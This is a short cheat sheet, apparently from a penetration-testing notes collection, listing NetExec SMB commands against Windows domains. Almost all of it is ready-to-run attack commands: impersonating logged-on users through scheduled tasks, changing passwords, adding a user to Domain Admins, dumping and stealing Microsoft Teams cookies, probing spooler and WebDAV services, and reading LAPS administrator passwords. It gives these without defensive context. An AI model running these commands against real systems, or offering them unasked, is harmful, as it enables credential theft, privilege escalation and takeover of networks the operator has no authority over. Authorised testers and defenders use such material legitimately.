# SMB Protocol: Miscellaneous SMB

```bash
# Impersonate logged-on users
nxc smb <ip> -u user -p pass -M schtask_as -o USER=targetuser CMD=whoami

# Change user password
nxc smb <ip> -u user -p pass --change-password newpassword

# Modify group membership
nxc smb <ip> -u admin -p pass --modify-group "Domain Admins" --add-user victimuser

# Dump Teams cookies
nxc smb <ip> -u user -p pass -M teams_localdb

# Steal Teams cookies
nxc smb <ip> -u user -p pass -M steal_teams_cookies

# Check spooler / WebDAV running
nxc smb <ip> -u user -p pass -M spooler
nxc smb <ip> -u user -p pass -M webdav

# Defeating LAPS — read password if privileged
nxc smb <ip> -u privilegeduser -p pass --laps
```

---
